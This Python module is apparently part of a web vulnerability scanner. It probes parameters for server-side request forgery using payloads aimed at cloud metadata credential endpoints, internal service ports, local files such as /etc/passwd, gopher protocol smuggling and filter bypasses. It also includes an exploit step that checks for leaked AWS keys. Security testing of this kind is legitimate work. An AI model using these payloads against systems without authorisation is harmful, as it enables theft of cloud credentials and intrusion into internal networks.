import asyncio
import logging
from typing import Optional

import httpx

from src.core.scanner_base import BaseScanner
from src.utils.http_utils import get_headers, resilient_request
from src.utils.url_utils import ensure_url_protocol

logger = logging.getLogger(__name__)

SSRF_PAYLOADS = [
    # AWS Cloud metadata
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/user-data/",
    "http://169.254.169.254/latest/dynamic/instance-identity/document",
    # Google Cloud metadata
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    # Azure metadata
    "http://169.254.169.254/metadata/instance?api-version=2017-08-01",
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
    # Internal network scanning
    "http://localhost:22",
    "http://localhost:80",
    "http://localhost:443",
    "http://localhost:3306",
    "http://localhost:5432",
    "http://localhost:6379",
    "http://localhost:9200",
    "http://localhost:27017",
    "http://localhost:8080",
    "http://127.0.0.1:22",
    "http://127.0.0.1:80",
    "http://127.0.0.1:443",
    "http://127.0.0.1:3306",
    "http://127.0.0.1:5432",
    "http://127.0.0.1:6379",
    "http://0.0.0.0:22",
    "http://0.0.0.0:80",
    "http://[::1]:80",
    # File protocol attempts
    "file:///etc/passwd",
    "file:///etc/hosts",
    "file:///proc/self/environ",
    "file:///c:/windows/system32/drivers/etc/hosts",
    # Protocol smuggling
    "gopher://127.0.0.1:25/",
    "gopher://127.0.0.1:6379/",
    "dict://127.0.0.1:11211/",
    "ftp://127.0.0.1/",
    # Bypass techniques
    "http://127.1/",
    "http://0/",
    "http://2130706433/",
    "http://017700000001/",
    "http://0x7f000001/",
    "http://localhost.localdomain/",
    "http://127.0.0.1.xip.io/",
    "http://[::ffff:127.0.0.1]/",
    "http://127.0.0.1.nip.io/",
    "http://localhost:80%09@evil.com",
    "http://localhost:80#@evil.com",
    "http://127.0.0.1:80?.burpcollaborator.net",
    "http://169.254.169.254%2F%2Fmetadata",
    "http://0x7f000001:80@collaborator.com",
    "https://127.0.0.1%2f%2e%2e@victim",
    # External collaboration servers (replace with your own)
    "http://burpcollaborator.net",
    "http://requestbin.net/r/test",
    "http://webhook.site/unique-id",
    "http://canarytokens.com/test",
    "http://{{COLLABORATOR}}",
    "https://{{COLLABORATOR}}",
]


class SSRFScanner(BaseScanner):
    def __init__(self, config=None, client=None):
        super().__init__(config, client)
        self.session_manager = None
        self.settings = config  # Use config as settings
        self.findings = []
        self._baseline_cache = {}
        self._disallowed_methods = set()

    async def scan(self, url, param_list=None):
        logger.debug(f"[SSRF] Testing {url} with params: {param_list}")
        url = ensure_url_protocol(url)
        from urllib.parse import urlparse, parse_qs
        existing_params = list(parse_qs(urlparse(url).query).keys())
        if param_list:
            params_to_test = param_list
        elif existing_params:
            params_to_test = existing_params
        else:
            params_to_test = ["url"]
        payloads = SSRF_PAYLOADS[:15]
        try:
            limits = getattr(self.settings, "payload_limits", {}) or {}
            limit = limits.get("ssrf") or limits.get("default")
            if limit:
                limit = int(limit)
                if limit > 0:
                    payloads = payloads[:limit]
        except Exception:
            pass  # Logged above or intentional skip
        for param in params_to_test:
            initial_count = len(self.findings)
            for payload in payloads:
                await self._test_request(url, param, payload, method="GET")
                if len(self.findings) > initial_count:
                    break
                await self._rate_limit(url)
                await self._test_request(url, param, payload, method="POST")
                if len(self.findings) > initial_count:
                    break
                await self._rate_limit(url)
                await self._test_request(
                    url, param, payload, method="POST", json_mode=True
                )
                if len(self.findings) > initial_count:
                    break
                await self._rate_limit(url)
        return self.findings


    async def _test_request(
        self,
        url: str,
        param: str,
        payload: str,
        method: str = "GET",
        json_mode: bool = False,
        header_inject: bool = False,
    ) -> None:
        if (url, method) in self._disallowed_methods:
            return
        headers = get_headers(session_manager=self.session_manager, deterministic=True)
        attempts = max(1, int(getattr(self.config, "max_retries", 3)))
        params = {param: payload}
        data: Optional[dict] = None
        json_data: Optional[dict] = None
        if json_mode:
            json_data = {param: payload}
        elif method == "POST":
            data = {param: payload}

        if header_inject:
            headers[param] = payload
        try:
            logger.debug(
                f"[SSRF] Trying {method} {url} param={param} payload={payload} json={json_mode}"
            )
            request_kwargs = {
                "headers": headers,
            }
            if method == "GET":
                request_kwargs["params"] = params
            elif method == "POST":
                request_kwargs["params"] = None if json_mode else params
                request_kwargs["data"] = data
                request_kwargs["json"] = json_data
            else:
                return
            r = await resilient_request(
                self.client,
                method,
                url,
                attempts=attempts,
                log=logger,
                **request_kwargs,
            )
            logger.debug(
                f"[SSRF] Got response: status={r.status_code} length={len(r.text)}"
            )
            if r and r.status_code == 405:
                self._disallowed_methods.add((url, method))
                return
            if r:
                # Baseline diffing: fetch clean baseline once per (url, param, method, json_mode)
                bkey = (url, param, method, json_mode)
                if bkey not in self._baseline_cache:
                    try:
                        b_kwargs = {"headers": headers}
                        if method == "GET":
                            b_kwargs["params"] = {param: "baseline_check"}
                        elif json_mode:
                            b_kwargs["json"] = {param: "baseline_check"}
                        else:
                            b_kwargs["data"] = {param: "baseline_check"}
                        b_resp = await resilient_request(
                            self.client, method, url, attempts=1, log=logger, **b_kwargs
                        )
                        self._baseline_cache[bkey] = b_resp.text if b_resp else ""
                    except Exception:
                        self._baseline_cache[bkey] = ""
                baseline_text = self._baseline_cache.get(bkey, "")
                baseline_lower = baseline_text.lower()
                # Strip verbatim, URL-decoded, and HTML-escaped reflected payload
                import html as _html
                from urllib.parse import unquote as _unquote
                clean_body = (
                    r.text.replace(payload, "")
                    .replace(_unquote(payload), "")
                    .replace(_html.escape(payload), "")
                )
                resp_lower = clean_body.lower()

                # Enhanced SSRF Detection Logic
                confidence_score = 0
                evidence_parts = []

                # 1) AWS metadata indicators (high confidence) - FIX: More specific patterns
                aws_indicators = [
                    "ami-id",
                    "instance-id",
                    "security-groups",
                    "iam/security-credentials",  # More specific
                    "instance-type",
                    "meta-data/",  # AWS specific path
                ]
                aws_matches = sum(
                    1 for ind in aws_indicators
                    if ind in resp_lower and ind not in baseline_lower
                )
                if aws_matches >= 2:  # Require at least 2 indicators
                    confidence_score += 70
                    evidence_parts.append(f"AWS_METADATA_DETECTED_{aws_matches}_MATCHES")
                elif aws_matches == 1:
                    confidence_score += 30  # Only 1 = lower confidence
                    evidence_parts.append("AWS_METADATA_POSSIBLE")

                # 2) Google Cloud metadata indicators - FIX: More specific
                gcp_indicators = [
                    "computemetadata/v1",  # Full path instead of just "compute"
                    "service-accounts/default",
                    "project/project-id",
                    "instance/zone",
                ]
                gcp_matches = sum(
                    1 for ind in gcp_indicators
                    if ind in resp_lower and ind not in baseline_lower
                )
                if gcp_matches >= 1:  # GCP indicators are specific enough
                    confidence_score += 60
                    evidence_parts.append("GCP_METADATA_DETECTED")

                # 3) Azure metadata indicators - FIX: Require multiple specific indicators
                azure_indicators = [
                    "resourcegroupname",  # Very specific
                    "subscriptionid",      # Very specific  
                    "vmid",                # Specific to Azure VMs
                    "metadata/instance",   # Azure path
                ]
                # REMOVED: "compute" and "network" - too generic!
                azure_matches = sum(
                    1 for ind in azure_indicators
                    if ind in resp_lower and ind not in baseline_lower
                )
                if azure_matches >= 2:  # Require 2+ specific indicators
                    confidence_score += 60
                    evidence_parts.append(f"AZURE_METADATA_DETECTED_{azure_matches}_MATCHES")
                elif azure_matches == 1:
                    confidence_score += 25  # Single indicator = low confidence
                    evidence_parts.append("AZURE_METADATA_POSSIBLE")

                # 4) File inclusion indicators
                file_indicators = [
                    "root:x:",
                    "daemon:",
                    "bin:",
                    "nobody:",
                    "[boot loader]",
                    "PATH=",
                ]
                if any(
                    indicator in clean_body and indicator not in baseline_text
                    for indicator in file_indicators
                ):
                    confidence_score += 50
                    evidence_parts.append("FILE_INCLUSION_DETECTED")

                # 5) Internal service responses
                service_indicators = {
                    "redis": ["redis_version:", "+PONG", "-ERR unknown command"],
                    "mysql": ["mysql_native_password", "mariadb"],
                    "postgresql": ["PostgreSQL", "fatal: password authentication"],
                    "elasticsearch": ["\"cluster_name\":", "\"lucene_version\":", "\"tagline\": \"You Know, for Search\""],
                    "mongodb": ["\"ok\": 1.0", "\"version\":", "\"network\":"],
                    "memcached": ["STAT pid", "STAT version"],
                }

                for service, indicators in service_indicators.items():
                    # Require indicator to be NEW (not already in baseline response)
                    if any(
                        indicator in clean_body and indicator not in baseline_text
                        for indicator in indicators
                    ):
                        confidence_score += 40
                        evidence_parts.append(f"INTERNAL_{service.upper()}_DETECTED")
                        break

                # 6) HTTP status code analysis
                # Removed generic +10 for HTTP 200 to prevent false positives
                if r.status_code == 200 and len(r.text) > 0 and confidence_score > 0:
                     # Only add confidence if we already have other signs
                     confidence_score += 10
                     evidence_parts.append("HTTP_200_WITH_CONTENT")

                # 7) Response time analysis (supporting signal only)
                request_time = getattr(r, "_request_time", 0)
                if confidence_score > 0 and request_time < 1 and any(
                    internal in payload
                    for internal in ["127.0.0.1", "localhost", "0.0.0.0"]
                ):
                    confidence_score += 10
                    evidence_parts.append("FAST_INTERNAL_RESPONSE")

                # 8) Content-type analysis (supporting signal only — never fires on plain JSON APIs)
                content_type = r.headers.get("content-type", "").lower()
                if confidence_score > 0 and "application/json" in content_type and any(
                    cloud in payload for cloud in ["169.254.169.254", "metadata"]
                ):
                    confidence_score += 25
                    evidence_parts.append("CLOUD_METADATA_JSON")

                # Only report if confidence is high enough
                if confidence_score >= 30:  # Minimum threshold for SSRF
                    severity = (
                        "Critical"
                        if confidence_score >= 70
                        else "High" if confidence_score >= 50 else "Medium"
                    )
                    evidence = (
                        f"Confidence: {confidence_score}% | "
                        + " | ".join(evidence_parts)
                        + f" | Response: {r.text[:300]}"
                    )
                    # Create finding
                    finding = await self.log_result(
                        section="ssrf",
                        url=url,
                        param=param,
                        payload=payload,
                        evidence=evidence,
                        method=method,
                        severity=severity,
                        confirmed=False,
                        extra={
                            "confidence_score": confidence_score,
                            "evidence_parts": evidence_parts,
                        },
                        extra_fields={
                            "json_mode": json_mode,
                            "header_inject": header_inject,
                        },
                    )

                    # Run PoC for high-confidence findings
                    if confidence_score >= 50:
                        try:
                            await self._exploit_poc(
                                url, param, method, headers, json_mode, header_inject
                            )
                        except Exception as e:
                            logger.debug(f"[SSRF] PoC failed: {e}")
                    return
        except httpx.RequestError as e:
            logger.error(
                f"[SSRF][ERROR] Request failed for {url} param={param} payload={payload}: {e}"
            )
        except Exception as e:
            logger.error(
                f"[SSRF][ERROR] Unexpected exception in _test_request for {url} param={param} payload={payload}: {e}"
            )

    async def _exploit_poc(
        self,
        url: str,
        param: str,
        method: str,
        headers,
        json_mode: bool,
        header_inject: bool = False,
    ) -> None:
        poc_payloads = [
            "http://169.254.169.254/latest/meta-data/iam/",
            "http://localhost:8080",
            "http://127.0.0.1:8080",
        ]
        for poc in poc_payloads:
            params = {param: poc}
            data: Optional[dict] = None
            json_data: Optional[dict] = None
            if json_mode:
                json_data = {param: poc}
            elif method == "POST":
                data = {param: poc}
            headers_copy = dict(headers)
            if header_inject:
                headers_copy[param] = poc
            try:
                if method == "GET":
                    r = await self.client.get(url, params=params, headers=headers_copy)
                elif method == "POST":
                    r = await self.client.post(
                        url,
                        params=None if json_mode else params,
                        data=data,
                        json=json_data,
                        headers=headers_copy,
                    )
                else:
                    continue
                if r and (
                    "AccessKeyId" in r.text
                    or "SECRET" in r.text
                    or "localhost" in r.text
                ):
                    logger.critical(
                        f"[SSRF][CONFIRMED][POC] SSRF to {poc} succeeded for {url}"
                    )
                    await self.log_result(
                        section="ssrf",
                        url=url,
                        param=param,
                        payload=poc,
                        evidence=r.text[:500],
                        method=method,
                        severity="High",
                        confirmed=True,
                        extra_fields={
                            "json_mode": json_mode,
                            "header_inject": header_inject,
                            "poc": True,
                        },
                    )
                    break
            except httpx.RequestError as e:
                logger.warning(
                    f"[SSRF][POC][ERROR] Request failed for {url} param={param} payload={poc}: {e}"
                )
            except Exception as e:
                logger.error(
                    f"[SSRF][POC][ERROR] Unexpected exception in _exploit_poc for {url} param={param} payload={poc}: {e}"
                )

